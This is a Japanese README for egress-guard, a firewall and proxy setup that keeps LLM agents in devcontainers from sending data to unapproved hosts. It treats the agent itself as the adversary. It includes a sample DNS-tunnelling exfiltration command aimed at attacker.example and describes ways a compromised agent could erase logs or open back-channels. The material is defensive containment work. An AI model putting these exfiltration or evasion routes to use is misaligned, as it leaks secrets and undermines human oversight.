# egress-guard

**LLM エージェントが動く devcontainer から、意図しない通信先へ出て行けなくする**ための egress 制御スクリプトです。

allowlist に載っていない宛先への外向き通信を遮断し、DNS をコンテナに割り当てられたリゾルバに固定します。プロンプトインジェクションやエージェントの暴走が起きても、秘密やソースコードを書き出せる先を限定することが目的です。

**先に読むと速いもの:** [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §1 の不変条件（I1〜I7）→ [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §1 の脅威モデル → 本 README。この 3 つで「何を守っていて、誰から守っているか」という前提が掴めます。本 README はその前提の上に立った**使い方**です。


| 文書                                                             | 内容                                                                    | 見るとき                     |
| -------------------------------------------------------------- | --------------------------------------------------------------------- | ------------------------ |
| 本 README                                                       | 使い方（セットアップと運用）                                                        | 導入する / 運用でつまずいた          |
| [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md)                               | **何が成り立つか**（不変条件・スクリプト仕様・受け入れ基準）                                      | 挙動の正確な定義が要る              |
| [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md)                           | **なぜそう作ったか**（脅威モデル・設計判断・受容した残余リスク）                                    | 「なぜこうなっていないのか」と思った       |
| [`docs/agent-brief.md`](./docs/agent-brief.md)                 | エージェント向け詳説（遮断の見え方・切り分け・設定変更の制約）                                       | エージェントに allowlist の変更を頼む |
| [`docs/archive/egress-guard-measuring-egress.md`](../../../docs/archive/egress-guard-measuring-egress.md)       | **宛先の実測手順とバンドルの保守**（IP の特定方法・何を許可しないか・実測記録）                           | 許可先を決める / バンドルを測り直す      |
| [`docs/archive/egress-guard-known-issues.md`](../../../docs/archive/egress-guard-known-issues.md)               | 未解決のもの（未実装・未検証・保留）                                                    | 踏んだ問題が既知かどうか調べる          |
| [`docs/archive/egress-guard-verification-record.md`](../../../docs/archive/egress-guard-verification-record.md) | 受け入れ検証の記録（カバレッジ・見逃した欠陥・手順）                                            | 何がどこまで確かめられているか知りたい      |
| [`docs/archive/egress-guard-web-search-fetch.md`](../../../docs/archive/egress-guard-web-search-fetch.md)       | 参考: Claude Code の WebSearch / WebFetch と egress の関係（本パッケージの仕様ではありません） | Web 取得が通らない              |

既定の `layer: "l7"` の構成を図にすると次のとおりです。dev は internal ネットワークにだけ乗り、外へ出る経路は egress-proxy の判定点 1 つだけです。

```mermaid
flowchart LR
  subgraph devc["dev コンテナ（internal ネットワークだけに乗る）"]
    cli["curl・npm など<br/>HTTPS_PROXY を読むクライアント"]
    psql["psql"] -- "TCP" --> socat["socat（任意）<br/>127.0.0.1:5432"]
    agent["エージェントが書いたコード<br/>nc / python / node"]
  end
  subgraph proxyc["egress-proxy コンテナ（internal と outward の両方に乗る）"]
    squid["squid :3128<br/>唯一の判定点・名前解決もここ"]
  end
  subgraph net["インターネット"]
    gh["api.github.com:443"]
    deb["deb.debian.org:80"]
    pg["db.example.com:5432"]
    other["一覧にない宛先・ポート"]
  end
  fw["firewall.json"]

  cli -- "CONNECT host:443<br/>GET http://host/" --> squid
  socat -- "CONNECT db.example.com:5432" --> squid
  agent -- "CONNECT 任意:任意" --> squid
  squid -- "許可" --> gh
  squid -- "許可" --> deb
  squid -- "許可" --> pg
  squid -. "拒否" .-x other
  devc -. "直接の経路なし<br/>外部名の DNS も引けない" .-x net
  fw -- "proxy イメージのビルド時に焼き込む<br/>（egress-proxy-bake）" --> squid
  fw -. "dev 側も同じファイルを読む" .-> devc
```


---

# できること・できないこと

## できること

- **漏洩先の限定** — allowlist 外への外向き通信を DROP します
- **DNS 経路の固定** — 53 番宛は、割り当てられたリゾルバ以外すべて DROP します
- **踏み台化の防止** — INPUT / OUTPUT / FORWARD すべて default DROP、IPv4 / IPv6 両方
- **プロジェクト単位の追加許可** — `firewall.json` で許可先を足せます

## できないこと（設計上の非目標）

- **悪性コンテンツの流入防止** — allowlist に GitHub や npm がある時点で任意のコンテンツは入ります
- **完全な exfil 防止** — 許可済みドメインへの GET クエリ経由など、低帯域の漏洩経路は残ります
- **DNS トンネリングの遮断** — 単一ネットワークの構成では、許可したリゾルバが再帰問い合わせをするため、L3/L4 では原理的に不可能です（internal ネットワークの構成なら塞がります。[internal ネットワークで DNS の持ち出しも塞ぐ（より推奨）](#internal-ネットワークで-dns-の持ち出しも塞ぐより推奨)）
- **L7 制御（メソッド別・パス別）** — `layer: "l7"` の proxy も TLS を終端しないため扱いません（[`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §2.23）

**想定している敵はコンテナ内で動くエージェント自身**です。前提と、各非目標を受容した理由は [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §1・§3。

---

# 動作の概要

`postStartCommand` から root 権限で実行されます。

1. **先にネットワークを閉じる** — IPv6 は最終状態（loopback 以外すべて拒否）へ、IPv4 は bootstrap テーブル（loopback・リゾルバ・確立済みセッションのみ）へ
2. 閉じた状態のまま、DNS だけを使って allowlist を構築する
3. `ipset swap` で差し替え、本番のフィルタテーブルを `iptables-restore` で一括適用する
4. 自己検証を実行する

**リビルド中に外部ネットワークを必要とする工程はありません。** 途中で強制終了された場合に何が保たれるかは [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §2.2。

**失敗したら panic テーブル**（loopback のみ許可、他は全 DROP）を適用して exit≠0 します。**`docker exec` は iptables を経由しないため、この状態でもコンテナには入れます。**`firewall.json` の検証エラーも同様です。`iptables` が使えると確認する前の失敗だけは、panic テーブルすら適用できないためルール未適用で終了します。

処理順序の詳細は [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §4.2、その根拠は [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §2.2・§2.8。

---

# 必要な環境

**6 つのパッケージと 2 つの capability が要ります**（`aggregate` を入れるなら 7 つ）。**どれが何に要るかは[セットアップ](#dockerfile-に追記するもの)の Dockerfile に書いてあります。** 削れるものを判断するときはそちらを見てください。

capability は `NET_ADMIN` と `NET_RAW`。**書く場所は構成で変わります**（[ネットワーク構成](#ネットワーク構成推奨)の各案を参照）。**`dockerComposeFile` を使うと `runArgs` は無視されるため、Compose 構成では `cap_add` に書きます。**

## DNS リゾルバ

コンテナに割り当てられたリゾルバ（`/etc/resolv.conf` の `nameserver` 行）を読み取り、**そのアドレス宛の 53 番だけを許可**します。それ以外の 53 番宛はすべて DROP します。**`layer: "l3"` ではこの遮断先を `egress-audit-v4` に記録します。** 既定の `layer: "l7"` ではこの ipset を作らず、拒否したことの記録は `fw-dns-drop:` の `LOG` ルールに留まります（[実現層](#実現層layer)）。

`nameserver` に IPv4 アドレスが 1 つも無い場合は、固定を緩めるのではなく **exit≠0 で停止します**。

> **単一ネットワークの構成では、これで DNS トンネリングは防げません。** 許可されたリゾルバは再帰問い合わせをするため、`dig <秘密をエンコードした名前>.attacker.example` は通ります。**埋め込みリゾルバでも同じです。** 受容している残余リスクとして扱っています（[`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §3.1）。internal ネットワークの構成ならこの転送自体が止まります（[internal ネットワークで DNS の持ち出しも塞ぐ（より推奨）](#internal-ネットワークで-dns-の持ち出しも塞ぐより推奨)）。

---

# セットアップ

**「エージェントが書き込める場所をポリシーの経路に入れない」という点をカバーするように設計されています。**repo 内の `.devcontainer/firewall.json` が「ソース」、`/etc/egress-guard/firewall.json` が「実効設定」という分離により、**再解決（CDN の IP 変動への追随）とポリシー変更が別の操作になります。** パッケージの更新も同じ経路で、rebuild したときに `/usr/local/bin` のコピーが入れ替わります。

## Dockerfile に追記するもの

**必要なのは 4 つです。** すべて root で、イメージビルド時に行います。

**2 と 3 を `node` が書き込めない場所へ置くことが要点です。**
**`postCreateCommand` では配置できません。** 既定で `remoteUser`（＝ `node`）として実行されるためです。  
配置を間違えたまま静かに弱い構成で動くことがないよう、スクリプト自身が起動時に所有者とパーミッションを検証し、違反していれば panic テーブルを適用して失敗します。

```dockerfile
USER root

# 1. 必要なパッケージ
RUN apt-get update && apt-get install -y --no-install-recommends \
      iptables   `# ルール適用。iptables-restore / ip6tables-restore を含む` \
      ipset      `# allowlist の保持` \
      iproute2   `# デフォルトゲートウェイの検出` \
      dnsutils   `# dig による名前解決` \
      jq         `# firewall.json のパースと検証` \
      curl       `# GitHub meta API の取得、自己検証` \
      aggregate  `# 任意。GitHub CIDR の集約。無ければ警告だけ出て続行する` \
  && apt-get clean && rm -rf /var/lib/apt/lists/*

# 2. スクリプトを /usr/local/bin へコピー（egress-proxy イメージから取り出す）
#    digest まで固定する。このスクリプトは root 所有の /usr/local/bin に置かれ、
#    4 のパスワードなし sudo の対象になる。タグのまま追従させると、イメージ側の
#    更新がそのままコンテナ内 root でのコード実行になる。
COPY --from=ghcr.io/himorogy/egress-proxy:1@sha256:<digest> \
     /usr/local/bin/init-project-firewall.sh /usr/local/bin/init-project-firewall.sh
RUN chown root:root /usr/local/bin/init-project-firewall.sh \
  && chmod 755 /usr/local/bin/init-project-firewall.sh

# 3. firewall.json を /etc/egress-guard へコピー（ビルドコンテキストに応じてパスを調整）
COPY firewall.json /etc/egress-guard/firewall.json
RUN chown -R root:root /etc/egress-guard \
  && chmod 755 /etc/egress-guard \
  && chmod 644 /etc/egress-guard/firewall.json

# 4. sudoers は init-project-firewall.sh だけを許可する
RUN printf 'node ALL=(root) NOPASSWD: /usr/local/bin/init-project-firewall.sh ""\n' \
      > /etc/sudoers.d/node-firewall \
  && chmod 0440 /etc/sudoers.d/node-firewall

USER node
```

雛形（`firewall.json` / `firewall.audit.json` / `firewall.example.json`）も同じイメージの `/usr/share/egress-guard/templates/` から取り出せます。

```dockerfile
COPY --from=ghcr.io/himorogy/egress-proxy:1@sha256:<digest> /usr/share/egress-guard/templates/ /usr/share/egress-guard/templates/
```

**runtime-base（devcontainer-base）を使う場合、スクリプトは既に焼かれているので 2 は要りません。**

## devcontainer.json に追記するもの

構成によらず必要なのは起動フックだけです。

```jsonc
"postStartCommand": "sudo /usr/local/bin/init-project-firewall.sh",
"waitFor": "postStartCommand"
```

`waitFor` を `postStartCommand` にしておくと、ファイアウォールの適用に失敗した状態でエディタが使えるようになる前に、失敗が表面化します。

## ネットワーク構成（推奨）

**推奨は「ユーザー定義ネットワークを、プロジェクトごとに 1 つ」です。**

- **Docker の埋め込みリゾルバ `127.0.0.11` が使えます。** デフォルトブリッジでは、ホスト側の DNS アドレス宛に外向きの穴が 1 つ開きます
- **1 つのネットワークを全プロジェクトで共有しないでください。** 同居するコンテナが相互に到達できる状態になります

判断の根拠（リゾルバの選択で何が変わるか、ホストの OS で影響が変わること、埋め込みリゾルバのデメリット、共有時に守れない点）は [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §4 を参照してください。

### internal ネットワークで DNS の持ち出しも塞ぐ（より推奨）

**何のために。** 上の構成でも、dev は Docker の埋め込みリゾルバに外部名を問い合わせられ、リゾルバは再帰的に転送する。`<秘密をエンコードした名前>.attacker.example` のような問い合わせは proxy のログにも firewall の記録にも残らず外へデータを持ち出せる（[DNS トンネリングは防げません](#dns-トンネリングは防げません)）。dev を `internal: true` のネットワークだけに載せ、egress-proxy を internal と外向きの両方に載せると、この転送が止まる。

**どう動くか。** dev は internal 側だけに、egress-proxy は internal と外向きの両方に載せる。**dev を外向きのネットワークにも載せると塞がったことにならない**——1 本でも外向きのネットワークに乗っていると転送が戻る。この性質の機序と根拠は `docs/conventions.md`「発見しにくい事実」を参照。完全な構成は [`images/devcontainer-base/examples/docker-compose.yaml`](../../devcontainer-base/examples/docker-compose.yaml) を参照してください。

**必要な Docker の版。** Moby 26.0.0-rc3 / 25.0.5 / 23.0.11 以降が要ります。devcontainer-base の雛形を使う場合に要る base の最低版は [`images/devcontainer-base/README.md`](../../devcontainer-base/README.md) を参照してください。

**internal と両立しない機能。** internal には外向きの経路もホストへの経路も無いため、`allowCidrs` と `allowHostPorts` は届きません。実現層 `l3` は dev 側の名前解決で allowlist を作るため、これも internal とは両立しません。これらを使う構成は従来どおり単一ネットワークのままにするしかなく、その場合は DNS の持ち出し経路が残ります。

**L7 実現層の適用ログの警告（`external DNS is still being forwarded`）の意味。** `layer: "l7"` を選んだ設定では、割り当て resolver が外部名を解決できたとき、自己検証がこの警告を適用ログに出します（L3 実現層では自己検証の分岐が異なり、この警告は出ません）。internal の構成でこの警告が出たら、dev が外向きのネットワークにも乗っている、または Docker の版が古いことを疑ってください。

保証: `docs/guarantees.md` の未検証の約束 B-c（起源 `0050-template-internal-network`）と、`tests/firewall-rules.test.sh` に対応する節（L7 実現層の警告そのもの）を参照。

### 案 A: Docker Compose を使う

**Compose はプロジェクトごとのユーザー定義ネットワーク（`<project>_default`）を自動で作ります。** `initializeCommand` も `--network` も不要で、`docker compose down` でネットワークも消えます。

```yaml
# .devcontainer/docker-compose.yaml
services:
  dev:
    build:
      context: .
      dockerfile: Dockerfile
    cap_add:
      - NET_ADMIN
      - NET_RAW
    volumes:
      - ../..:/workspaces:cached
    command: sleep infinity
```

```jsonc
// .devcontainer/devcontainer.json
{
  "name": "my project",
  "dockerComposeFile": "docker-compose.yaml",
  "service": "dev",
  "workspaceFolder": "/workspaces/my-project",
  "remoteUser": "node",
  "postStartCommand": "sudo /usr/local/bin/init-project-firewall.sh",
  "waitFor": "postStartCommand"
}
```

### 案 B: `initializeCommand` でネットワークを用意する

Compose を使用しない場合はこちらです。ネットワーク名にプロジェクト名を含めることで、**設定文字列を全プロジェクトで同一にしたまま**分離できます。

```jsonc
// .devcontainer/devcontainer.json
"initializeCommand": "docker network inspect egress-guard-${localWorkspaceFolderBasename} >/dev/null 2>&1 || docker network create egress-guard-${localWorkspaceFolderBasename} 2>/dev/null || true",
"runArgs": [
  "--cap-add=NET_ADMIN",
  "--cap-add=NET_RAW",
  "--network=egress-guard-${localWorkspaceFolderBasename}"
]
```

> 使い終わったネットワークは `initializeCommand` では消えません。案 B を採る場合は定期的に `docker network prune` してください。

### デフォルトブリッジのまま運用する場合

非推奨ですが動作します。起動時に次の警告が出ます。

```
[firewall] WARNING: DNS pinned to 192.168.65.7 (not the Docker embedded resolver).
[firewall] WARNING: This container is not on a user defined Docker network. See the README for the stronger setup.
```



---

# firewall.json

プロジェクト固有の追加許可を書きます。

**読まれるのは `/etc/egress-guard/firewall.json` だけです。** 見つからない場合は基底プロファイルのみで動作します。理由は[なぜこの置き方なのか](#なぜこの置き方なのか)を参照してください。

repo 側の `.devcontainer/firewall.json` はそのソースであり、**イメージを再ビルドしたときに反映されます。** 再ビルド前に内容を検証したい場合は、パスを明示して `--check-config` にかけてください。

```sh
# 再ビルド前に repo 側のコピーを検証する
init-project-firewall.sh --check-config --config .devcontainer/firewall.json

# 現在インストールされている設定を検証する
init-project-firewall.sh --check-config
```

## テンプレート

`templates/` の 3 つをプロジェクトの `.devcontainer/firewall.json` にコピーして使ってください。通常は `firewall.json`（`enforce`、追加許可なし）、新規プロジェクトの立ち上げには `firewall.audit.json`（`audit` で始めて宛先を実測する）、全フィールドを埋めた見本が `firewall.example.json` です。

**雛形の `profile` は Claude Code + npm + git を想定した最小構成です**（`anthropic`、`anthropic-updates`、`npm`、`github`）。**codex を使うなら `openai` を、VS Code の拡張を入れるなら `vscode` を足してください。** 使わないものは足さないでください（[基底プロファイル](#基底プロファイルprofile)）。

## 記入例

**有効なフィールドは、ここに挙げたものだけです。** 未知のフィールドがあると設定全体が拒否されます（タイプミスが黙って無視されるのを防ぐため）。`version` は必須で、それ以外はすべて省略できます。

```jsonc
{
  // スキーマ版。必須。1 と 2 を受理する（省略は拒否される）
  "version": 2,

  // 実現層。省略時は l7。l3 を明示すると選べる（詳細は下の「実現層」）
  // "layer": "l3",

  // 基底プロファイルの選択。省略すると空 = 何も許可しない
  "profile": ["anthropic", "anthropic-updates", "openai", "npm", "github"],

  // "enforce"（既定。allowlist 外を遮断）か "audit"（遮断せず記録だけ）
  "mode": "enforce",

  // 追加で許可するホスト名。version 2 では先頭ドット（.example.com）で
  // ドメインとそのサブドメインをまとめて許可できる。* によるワイルドカードは書けない
  "allowDomains": ["registry.example.com"],

  // 追加で許可する CIDR。私設アドレス帯・プレフィックス長 8 未満は書けない
  "allowCidrs": ["203.0.113.0/24"],

  // ホスト宛に開ける TCP ポート。相手はデフォルトゲートウェイと
  // host.docker.internal の 2 つで、サブネット全体ではない
  "allowHostPorts": [5432]

  // listen する sshd を運用する場合のみ書く。inbound を 1 本開ける宣言になる。
  // 省略時は sshd 規則が一切出ない（既定値は無い）。下の「inbound」を読むこと
  // "sshdPort": 22
}
```

> **実際のファイルにコメントは書けません。** `jq` でパースするため、上のコメントを残したままだと**不正な JSON として拒否され、コンテナは panic テーブル（loopback 以外すべて遮断）で起動します。** 貼るときは落としてください。

型・必須・拒否条件の正確な定義は [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §3.1。`allowDomains` にワイルドカードが使えない理由は[こちら](#ワイルドカードドメインは使えません)。

## 実現層（`layer`）

version 2 の設定は `layer` でファイアウォールの実現層を選べます。値は `"l7"` と `"l3"` の2つです。**省略時は `l7`。`l3` は明示したときだけ選べます。** `version` が `1` の設定は、`layer` を書けないまま常に `l3` として扱われます（`version` 自体は省略できません。[記入例](#記入例)を参照）。

```json
{
	"version": 2,
	"layer": "l3",
	"profile": ["anthropic", "npm"],
	"allowDomains": ["registry.example.com"]
}
```

`l3`（現行の ipset ベースの allowlist）を選ぶと、次を諦めることになります。

- **先頭ドット（`.example.com`）の記法が書けません。** L3 は起動時に解決した IP の集合としてドメインを実現するため、ゾーンの子孫を列挙する手段がなく、受理すれば apex だけが許可されサブドメインが黙って落ちるため（[ワイルドカードドメインは使えません](#ワイルドカードドメインは使えません)を参照）
- **アドレスが動くドメインを `allowDomains` に書けません。** [アドレスが動くドメインは `allowDomains` に書けません](#アドレスが動くドメインは-allowdomains-に書けません)のとおり、L3 は起動時に解決した IP でしか判定しません

既定の `l7` にはこの2つの制限がありません。

保証: `docs/guarantees.md` の `tests/firewall-config.test.sh` に対応する節を参照。

## L7 sidecar を用意する

**`layer` の既定 `l7` を使うには、`egress-proxy` という名前の sidecar コンテナが要ります。** 立っていないと `init-project-firewall.sh` は最終テーブルを組む段で `egress-proxy` の名前解決に失敗し、非ゼロで終了して panic テーブル（loopback のみ許可）に落ちます。`l3` を明示した設定ではこの sidecar は不要です。

sidecar は配布イメージ [`ghcr.io/himorogy/egress-proxy`](../../egress-proxy/README.md) を使います。
プロジェクトの compose に `dockerfile_inline` で次の3行を書いてください。

```yaml
services:
  egress-proxy:
    build:
      dockerfile_inline: |
        FROM ghcr.io/himorogy/egress-proxy:1
        COPY firewall.json /firewall.json
        RUN egress-proxy-bake /firewall.json
```

`CONNECT` が 1 往復する間の動きは次のとおりです。

```mermaid
sequenceDiagram
  autonumber
  participant C as dev のクライアント
  participant S as egress-proxy（squid）
  participant D as 宛先 api.github.com
  C->>S: TCP 接続（egress-proxy:3128）
  C->>S: CONNECT api.github.com:443
  Note over S: http_access を上から評価<br/>名前解決もここで行う
  S->>D: 自分で解決した IP へ TCP 接続
  S-->>C: 200 Connection established
  rect rgba(0, 168, 107, 0.12)
    C->>D: TLS（SNI・暗号文）
    D->>C: TLS（暗号文）
    Note over S: 中身は読まずにバイトを中継するだけ
  end
  Note over S: 切断時に access.log へ 1 行
```

焼いてあるもの・タグ体系・リリース手順は [`images/egress-proxy/README.md`](../../egress-proxy/README.md) を参照してください。
完全な compose の書き方は `images/devcontainer-base/examples/docker-compose.yaml` の `egress-proxy` service を参照してください。
`dev` 側に足すのは次の3つです。

- `depends_on: [egress-proxy]` — 名前解決の前提を満たす起動順
- `HTTP_PROXY` / `HTTPS_PROXY`（大文字・小文字の両方。`curl` と `apt` は小文字しか読まない）、`no_proxy` / `NO_PROXY`（`localhost,127.0.0.1`。loopback 宛の内部通信まで proxy へ回さないため）、`NODE_USE_ENV_PROXY=1`（Node の `fetch` は既定で proxy 環境変数を読まない）
- proxy のログを読むための named volume（[proxy のログを読む](#proxy-のログを読む)）

**ACL と `mode` はイメージのビルド時に焼き込まれます。**
`dockerfile_inline` の `RUN egress-proxy-bake /firewall.json` が `firewall.json` を読んで `--print-proxy-acl` の出力と `mode` をイメージに入れるため、`allowDomains` や `mode` を変えたら sidecar 側も再ビルドが要ります（`dev` と同じ操作で両方に反映されます）。
実行中のコンテナに ACL を差し替える経路はありません。
`restart` で設定を再読込させたくなりますが、そうすると sidecar を落とすことが `firewall.json` の再読込になり、`dev` から 3128 番へ到達できる以上それはエージェントに届く操作面になります。

**git を ssh で使っている場合、proxy 環境変数は効きません。** `ssh_config` に `HTTP_PROXY` を読む記述はないためです。`ProxyCommand` で `CONNECT` に載せるか、`url.https://github.com/.insteadOf` で https 経由へ書き換えてください（このリポジトリ自身は https + トークンで認証しているため、この機構は入れていません）。

保証: `docs/guarantees.md` の `tests/firewall-rules.test.sh` に対応する節を参照。

## proxy のログを読む

allowlist を通り抜けた宛先も、`mode: "audit"` で通した宛先も、`egress-proxy` の access log に名前で残ります（`enforce` / `audit` のどちらでも）。`dev` からは読み取り専用でしか見えません — 書ける状態にすると、侵害されたエージェントが自分の通信記録を消せるためです。

```sh
tail -f /var/log/egress-proxy/access.log
```

ホスト側から見るなら `docker compose logs egress-proxy` でも代わりになります。

保証: `docs/guarantees.md` の `tests/firewall-rules.test.sh` に対応する節を参照。

## L7 の実機での確認

このリポジトリ自身の `.devcontainer` 構成が `layer: "l7"`（既定）で動くことは、`images/shared/egress-guard/tests/verify-l7.sh` で確認できます。Docker と外向きの到達性が要るため `pnpm test` には含まれません。ホストで次を実行してください。

```sh
pnpm verify:l7
```

apt-get 経由の疎通、先頭ドットで許可したドメインの具体名への到達、未許可ドメインの拒否、proxy を無視した直接接続の遮断、ACL の変更に再ビルドが要ることなどを確認します。実行結果と環境（ホストの OS・Docker の版・iptables のバックエンド）は [`docs/archive/egress-guard-verification-record.md`](../../../docs/archive/egress-guard-verification-record.md) に記録します。

## 基底プロファイル（`profile`）

パッケージ側が保守しているドメインの束です。**必要なものだけを明示的に選びます。**


| バンドル                | ドメイン                                                                                                            |
| ------------------- | --------------------------------------------------------------------------------------------------------------- |
| `anthropic`         | `api.anthropic.com`、`platform.claude.com`                                                                       |
| `anthropic-updates` | `downloads.claude.ai`、`downloads.claude.com`                                                                    |
| `openai`            | `auth.openai.com`、`chatgpt.com`                                                                                 |
| `npm`               | `registry.npmjs.org`                                                                                            |
| `vscode`            | `marketplace.visualstudio.com`、`vscode.blob.core.windows.net`、`update.code.visualstudio.com`                    |
| `github`            | `github.com`、`api.github.com`、`codeload.github.com`、`objects.githubusercontent.com`、`raw.githubusercontent.com` |


- **`profile` を省略すると基底プロファイルは空です。** 既定で開くものはありません
- 配列で選びます。文字列 1 つでも書けます（`"profile": "github"`）
- `layer: "l3"` を選んだ設定では、`github` を選んだときだけ GitHub meta API から取得した CIDR が追加されます。既定の `l7` ではこの取得を行いません — GitHub へは proxy 側の ACL を通じて名前のまま到達します（[実現層](#実現層layer)）
- **`anthropic-updates` は Claude Code の自動アップデート配信元です。バージョンを固定したいなら選ばないでください**（遮断しても Claude Code は動き、更新だけが失敗します）
- **`openai` は ChatGPT サブスクリプション経路で実測したものです。** API キー経路（`api.openai.com`）は含みません。必要なら `allowDomains` に書いてください

**既定を「何も許可しない」にしてあるのは、ファイアウォールの既定は deny だからです。** 書き忘れは遮断として現れます。allowlist は小さいほど、漏洩先として使える宛先が減ります。

> **`"profile": "default"` は受理されません。** 以前のバージョンで「全バンドル」を意味していた名前です。バンドルを明示的に列挙してください。

**バンドルの中身は他社製品のエンドポイントなので、測り直しが要ります。** テレメトリ・ログ送信・feature flag は入れていません。**その判断基準・実測結果・測り方は [`docs/archive/egress-guard-measuring-egress.md`](../../../docs/archive/egress-guard-measuring-egress.md)、バンドル方式を選んだ理由は [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §2.17。**

## 何が許可されているか見る

```sh
init-project-firewall.sh --print-allowlist
```

基底プロファイルと `firewall.json` の内容をマージした結果を出力します。**非特権で実行でき、ネットワークにも触りません**（DNS 解決も meta API の取得も行いません）。遮断されている状態でも読めます。

**「常に許可されているドメイン」は無くなりました。** `profile` で選べる以上、切り分けの基準はこの出力から取ってください。

## 拒否される値

効力を持つ `firewall.json` は root 所有ですが、その内容は repo から来る以上、**攻撃者が書いたデータとして扱います。** ワイルドカードを含むドメイン、シェルのメタ文字や空白を含む文字列、`0.0.0.0/0` とプレフィックス長 8 未満の CIDR、私設アドレス帯（RFC1918・**CGNAT の `100.64.0.0/10**`・loopback・link-local・multicast / 予約）を含む CIDR、範囲外のポート番号が拒否されます。**判定は前方一致ではなく数値レンジの重複なので、`100.0.0.0/8` のような包含するスーパーネットも通りません。** 完全な一覧は [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §3.2。

**同じ検査は DNS 応答にも掛かります。** 許可したドメインが `169.254.169.254` を返しても allowlist には入りません（[`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §2.9）。

`firewall.json` は **PR レビュー必須ファイル**として扱ってください。

## ホストゲートウェイの扱い

ホスト網は**既定で不許可**です。必要なポート（ローカル DB など）だけを `allowHostPorts` で開けてください。対象になるアドレスはデフォルトゲートウェイ（`ip route show default`）と `host.docker.internal` の解決結果（私設アドレスであることを検証）の 2 つだけです。

**Docker Desktop ではこの 2 つが別のアドレスになります。** 実測ではゲートウェイ経由でホストに届かず、`host.docker.internal` 側でのみ到達しました（[`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §2.15）。

どちらも取得できない状態で `allowHostPorts` が指定されている場合は、要求された許可を黙って落とすのではなく exit≠0 で停止します。

## inbound は既定で閉じています（`sshdPort`）

**外から入ってくる接続は、loopback と確立済みセッションを除いてひとつも通しません。**

これは「サービスを守る」ための規則ではなく、**egress 規制の一部**です。inbound 接続を 1 本許すと、以後その接続の上を流れる送信は確立済みセッション扱いになり、**allowlist を経由せずにデータを外へ出せます**（逆方向チャネル）。つまり **inbound を開けることは、egress の穴を 1 本開けること**です。

コンテナ内で **listen する sshd** を動かしている場合だけ、そのポートを `firewall.json` に書きます。

```json
{ "version": 1, "sshdPort": 22 }
```

書いたポートは bootstrap テーブル・最終テーブル・panic テーブルのすべてで開きます。**指定は上記の穴を受け入れる宣言です。** 同居するコンテナからも叩ける口になる点は [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §4.4 を参照してください。

**`docker exec` で入る運用（`sshd -i` を含む）では書く必要はありません。** その経路は iptables を通らないため、`sshdPort` を書かなくても影響を受けません。

> **0.2.0 での破壊的変更:** 0.1.x では `sshdPort` の既定値が `22` で、**書かなくても 22 番の inbound が開いていました。** 0.2.0 では既定値が無くなり、**書かなければ開きません。** listen する sshd を運用している場合は `"sshdPort": 22` を明示してください。無効化のために `0` を書くことはできません（従来どおり拒否されます）— 無効化はキーを書かないことで表現します。

---

# モードと運用

**この節は `layer: "l3"` の記録機構（ipset `egress-audit-v4`）を説明しています。** 既定の `l7` では、記録の場所が `egress-proxy` のログに変わります。詳細は[proxy のログを読む](#proxy-のログを読む)。

## enforce（既定）

allowlist 外の外向き通信を REJECT します。`l3` では、遮断された宛先が ipset `egress-audit-v4` に記録されるため、何が弾かれたかを後から確認できます。

## audit

新規プロジェクトの立ち上げ用です。allowlist 外の外向き通信を**遮断せず**、遮断されるはずだった宛先を記録します。`l3` では ipset `egress-audit-v4` へ、`l7` では `egress-proxy` のログへ、名前で記録されます（`l3` の IPv4 側は `fw-audit:` プレフィックスの `LOG` ルールも入りますが、**多くの環境では出力されません**。運用の前提にしないでください。理由は [`docs/archive/egress-guard-measuring-egress.md`](../../../docs/archive/egress-guard-measuring-egress.md)）。

```json
{ "version": 1, "mode": "audit" }
```

数日運用して記録から必要な宛先を収集し、`firewall.json` に転記してから `enforce` に切り替える、という流れを想定しています。静的 allowlist の「事前に全部知らないと使えない」問題への緩和策です。**記録は `enforce` でも行われますが、収集は `audit` で行ってください**（理由は [`docs/archive/egress-guard-measuring-egress.md`](../../../docs/archive/egress-guard-measuring-egress.md)）。

**audit でも遮断されるものが 3 つあります** — DNS 固定・IPv6・INPUT です。緩むのは IPv4 の外向き通信だけで、一覧と各項目の理由は [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §6.2。`l7` では、この3つに加えて、proxy を経由しない直接接続も audit のままブロックされます — 緩むのは「proxy が allowlist に無い宛先を通す」ことだけです。

IPv6 の試行はログ（`fw-drop6:`）に残ります。**silent DROP ではなく `icmp6-adm-prohibited` で即断します**（AAAA を持つ許可先への接続が、IPv4 へフォールバックするまで待たされないため）。

## 遮断された宛先を調べる（`l3`）

allowlist を通らなかった宛先 IP は ipset `egress-audit-v4` に溜まります（`enforce` / `audit` の両モード）。読むには root が要ります。

```sh
docker exec -u root <container> ipset list egress-audit-v4
```

**読み方・IP から名前を戻す手順・何を allowlist に足して何を足さないかは [`docs/archive/egress-guard-measuring-egress.md`](../../../docs/archive/egress-guard-measuring-egress.md) に集約してあります。** `timeout` の残量から新旧を判断する方法、CDN 上では名前を特定しきれないこと、その場合の決着のつけ方まで、まとめてそちらにあります。

`layer: "l7"`（既定）では、この ipset は作られません。宛先は[proxy のログを読む](#proxy-のログを読む)を参照してください。

## 再適用

allowlist は起動時の名前解決に基づくため、CDN の IP 変動で許可先に到達できなくなることがあります。

```sh
sudo /usr/local/bin/init-project-firewall.sh
```

再実行すれば回復します。何度実行しても同じ結果になります（冪等）。

